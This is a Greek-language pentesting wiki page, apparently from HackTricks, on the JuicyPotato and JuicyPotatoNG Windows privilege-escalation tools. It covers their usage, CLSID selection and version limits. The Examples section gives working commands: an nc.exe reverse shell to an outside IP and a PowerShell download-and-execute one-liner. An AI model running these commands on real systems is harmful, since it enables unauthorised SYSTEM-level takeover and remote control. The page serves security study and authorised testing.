# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > Το JuicyPotato είναι παρωχημένο. Γενικά λειτουργεί σε εκδόσεις Windows έως και τα Windows 10 1803 / Windows Server 2016. Οι αλλαγές που εισήγαγε η Microsoft από τα Windows 10 1809 / Server 2019 έσπασαν την αρχική τεχνική. Για αυτές τις εκδόσεις και νεότερες, εξετάστε σύγχρονες εναλλακτικές, όπως PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato και άλλες. Δείτε την παρακάτω σελίδα για ενημερωμένες επιλογές και οδηγίες χρήσης.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (κατάχρηση των golden privileges) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Μια πιο «γλυκιά» έκδοση του_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, με λίγη επιπλέον ισχύ, δηλαδή **ένα ακόμη εργαλείο τοπικής κλιμάκωσης προνομίων, από λογαριασμούς υπηρεσιών Windows σε NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Μπορείτε να κατεβάσετε το juicypotato από το [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Σύντομες σημειώσεις συμβατότητας

- Λειτουργεί αξιόπιστα έως τα Windows 10 1803 και τα Windows Server 2016, όταν το τρέχον περιβάλλον διαθέτει SeImpersonatePrivilege ή SeAssignPrimaryTokenPrivilege.
- Έπαψε να λειτουργεί λόγω των ενισχύσεων ασφαλείας της Microsoft στα Windows 10 1809 / Windows Server 2019 και σε νεότερες εκδόσεις. Για αυτές τις εκδόσεις, προτιμήστε τις εναλλακτικές που παρατίθενται παραπάνω.

### Σύνοψη <a href="#summary" id="summary"></a>

[**Από το αρχείο Readme του juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[Το RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) και οι [παραλλαγές](https://github.com/decoder-it/lonelypotato) του αξιοποιούν την αλυσίδα κλιμάκωσης προνομίων που βασίζεται στην [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [υπηρεσία](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) με ακροατή MiTM στη διεύθυνση `127.0.0.1:6666` και όταν διαθέτετε τα προνόμια `SeImpersonate` ή `SeAssignPrimaryToken`. Κατά την εξέταση μιας έκδοσης των Windows, εντοπίσαμε μια διαμόρφωση όπου η `BITS` ήταν απενεργοποιημένη σκόπιμα και η θύρα `6666` ήταν κατειλημμένη.

Αποφασίσαμε να οπλοποιήσουμε το [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG): **Γνωρίστε το Juicy Potato**.

> Για τη θεωρία, δείτε το [Rotten Potato - Κλιμάκωση προνομίων από λογαριασμούς υπηρεσιών σε SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) και ακολουθήστε την αλυσίδα συνδέσμων και παραπομπών.<sup>[[4]](#references)</sup>

Εκτός από την `BITS`, μπορούν να αξιοποιηθούν αρκετοί διακομιστές COM. Αρκεί να:

1. μπορούν να δημιουργηθούν από τον τρέχοντα χρήστη, συνήθως έναν «χρήστη υπηρεσίας» με δικαιώματα πλαστοπροσωπίας
2. υλοποιούν τη διασύνδεση `IMarshal`
3. εκτελούνται ως χρήστης με αυξημένα προνόμια (SYSTEM, Administrator, …)

Μετά από δοκιμές, καταρτίσαμε και ελέγξαμε μια εκτενή λίστα με [ενδιαφέροντα CLSID](http://ohpe.it/juicy-potato/CLSID/) σε διάφορες εκδόσεις των Windows.

### Ζουμερές λεπτομέρειες <a href="#juicy-details" id="juicy-details"></a>

Το JuicyPotato σάς επιτρέπει να:<sup>[[1]](#references)</sup>

- **CLSID-στόχος** _επιλέξτε όποιο CLSID θέλετε._ [_Εδώ_](http://ohpe.it/juicy-potato/CLSID/) _μπορείτε να βρείτε τη λίστα ταξινομημένη ανά λειτουργικό σύστημα._
- **Θύρα ακρόασης COM** _ορίστε τη θύρα ακρόασης COM που προτιμάτε (αντί της σταθερά ορισμένης τιμής 6666 που μεταδίδεται μέσω marshaling)_
- **Διεύθυνση IP ακρόασης COM** _δεσμεύστε τον διακομιστή σε οποιαδήποτε διεύθυνση IP_
- **Λειτουργία δημιουργίας διεργασίας** _ανάλογα με τα δικαιώματα του χρήστη του οποίου γίνεται η πλαστοπροσωπία, μπορείτε να επιλέξετε:_
  - `CreateProcessWithToken` (απαιτεί `SeImpersonate`)
  - `CreateProcessAsUser` (απαιτεί `SeAssignPrimaryToken`)
  - `both`
- **Διεργασία προς εκκίνηση** _εκκινήστε ένα εκτελέσιμο αρχείο ή σενάριο, αν η εκμετάλλευση πετύχει_
- **Παράμετροι διεργασίας** _προσαρμόστε τις παραμέτρους της διεργασίας που εκκινείται_
- **Διεύθυνση διακομιστή RPC** _για πιο διακριτική προσέγγιση, μπορείτε να πραγματοποιήσετε έλεγχο ταυτότητας σε εξωτερικό διακομιστή RPC_
- **Θύρα διακομιστή RPC** _χρήσιμο αν θέλετε να πραγματοποιήσετε έλεγχο ταυτότητας σε εξωτερικό διακομιστή και το τείχος προστασίας αποκλείει τη θύρα `135`…_
- **Λειτουργία TEST** _κυρίως για δοκιμές, π.χ. για τη δοκιμή CLSID. Δημιουργεί το DCOM και εμφανίζει τον χρήστη του διακριτικού πρόσβασης. Δείτε_ [_εδώ για δοκιμές_](http://ohpe.it/juicy-potato/Test/)

### Χρήση <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Τελικές σκέψεις <a href="#final-thoughts" id="final-thoughts"></a>

[**Από το αρχείο Readme του juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Αν ο χρήστης έχει δικαιώματα `SeImpersonate` ή `SeAssignPrimaryToken`, τότε είστε **SYSTEM**.

Είναι σχεδόν αδύνατο να αποτραπεί η κατάχρηση όλων αυτών των διακομιστών COM. Θα μπορούσατε να εξετάσετε το ενδεχόμενο τροποποίησης των δικαιωμάτων αυτών των αντικειμένων μέσω του `DCOMCNFG`, αλλά καλή τύχη — θα είναι δύσκολο.

Η ουσιαστική λύση είναι να προστατεύσετε τους ευαίσθητους λογαριασμούς και τις εφαρμογές που εκτελούνται με λογαριασμούς `* SERVICE`. Η απενεργοποίηση του `DCOM` θα περιόριζε σίγουρα αυτήν την εκμετάλλευση, αλλά θα μπορούσε να έχει σοβαρές επιπτώσεις στο υποκείμενο λειτουργικό σύστημα.

Από: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## JuicyPotatoNG (2022+)

Το JuicyPotatoNG επαναφέρει μια τοπική κλιμάκωση προνομίων τύπου JuicyPotato σε σύγχρονα Windows, συνδυάζοντας:<sup>[[2]](#references)</sup>
- Επίλυση DCOM OXID προς τοπικό διακομιστή RPC σε επιλεγμένη θύρα, αποφεύγοντας τον παλιό ακροατή στη σταθερή διεύθυνση 127.0.0.1:6666.
- Ένα άγκιστρο SSPI για την υποκλοπή και την πλαστοπροσωπία του εισερχόμενου ελέγχου ταυτότητας SYSTEM, χωρίς να απαιτείται το RpcImpersonateClient, το οποίο επιτρέπει επίσης τη χρήση του CreateProcessAsUser όταν είναι διαθέσιμο μόνο το SeAssignPrimaryTokenPrivilege.
- Τεχνάσματα για την ικανοποίηση των περιορισμών ενεργοποίησης DCOM (π.χ. της παλαιότερης απαίτησης για την ομάδα INTERACTIVE κατά τη στόχευση κλάσεων PrintNotify / ActiveX Installer Service).

Σημαντικές σημειώσεις (η συμπεριφορά αλλάζει ανάμεσα στις εκδόσεις):<sup>[[2]](#references)</sup>
- Σεπτέμβριος 2022: Η αρχική τεχνική λειτουργούσε σε υποστηριζόμενους στόχους Windows 10/11 και Server χρησιμοποιώντας το «τέχνασμα INTERACTIVE».
- Ενημέρωση των δημιουργών τον Ιανουάριο του 2023: Η Microsoft απέκλεισε αργότερα το τέχνασμα INTERACTIVE. Ένα διαφορετικό CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) επαναφέρει τη δυνατότητα εκμετάλλευσης, αλλά μόνο σε Windows 11 / Server 2022, σύμφωνα με την ανάρτησή τους.

Βασική χρήση (περισσότερες σημαίες στη βοήθεια):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Αν στοχεύετε Windows 10 1809 / Server 2019, όπου το κλασικό JuicyPotato έχει διορθωθεί, προτιμήστε τις εναλλακτικές που παρατίθενται στην κορυφή (RoguePotato, PrintSpoofer, EfsPotato/GodPotato κ.λπ.). Η έκδοση NG ενδέχεται να είναι κατάλληλη μόνο σε ορισμένες περιπτώσεις, ανάλογα με την έκδοση και την κατάσταση της υπηρεσίας.

## <span class="translation-source-anchor" id="examples"></span>Παραδείγματα

Σημείωση: Επισκεφθείτε [αυτή τη σελίδα](https://ohpe.it/juicy-potato/CLSID/) για μια λίστα CLSID που μπορείτε να δοκιμάσετε.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Λήψη αντίστροφου κελύφους nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Αντίστροφο κέλυφος PowerShell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Εκκίνηση νέου CMD (αν έχετε πρόσβαση RDP)

![Αντίστροφο κέλυφος PowerShell - Εκκίνηση νέου CMD (αν έχετε πρόσβαση RDP): Εκκίνηση νέου CMD (αν έχετε πρόσβαση RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Προβλήματα με CLSID

Συχνά, το προεπιλεγμένο CLSID που χρησιμοποιεί το JuicyPotato **δεν λειτουργεί** και η εκμετάλλευση αποτυγχάνει. Συνήθως απαιτούνται πολλές προσπάθειες για να βρεθεί ένα **λειτουργικό CLSID**. Για να βρείτε μια λίστα με CLSID προς δοκιμή για ένα συγκεκριμένο λειτουργικό σύστημα, επισκεφθείτε αυτήν τη σελίδα:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Έλεγχος CLSID**

Αρχικά, θα χρειαστείτε ορισμένα εκτελέσιμα αρχεία εκτός από το juicypotato.exe.

Κατεβάστε το [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) και φορτώστε το στη συνεδρία PS σας, και κατεβάστε και εκτελέστε το [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Αυτό το σενάριο θα δημιουργήσει μια λίστα με πιθανά CLSID προς δοκιμή.

Στη συνέχεια, κατεβάστε το [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(αλλάξτε τη διαδρομή προς τη λίστα CLSID και προς το εκτελέσιμο αρχείο juicypotato) και εκτελέστε το. Θα αρχίσει να δοκιμάζει κάθε CLSID και, **όταν αλλάξει ο αριθμός θύρας, αυτό σημαίνει ότι το CLSID λειτούργησε**.

**Ελέγξτε** τα λειτουργικά CLSID **χρησιμοποιώντας την παράμετρο -c**

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Αρχείο README του Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Δίνοντας στο JuicyPotato μια δεύτερη ευκαιρία: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Σελίδα έργου Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - Κλιμάκωση προνομίων από λογαριασμούς υπηρεσιών σε SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
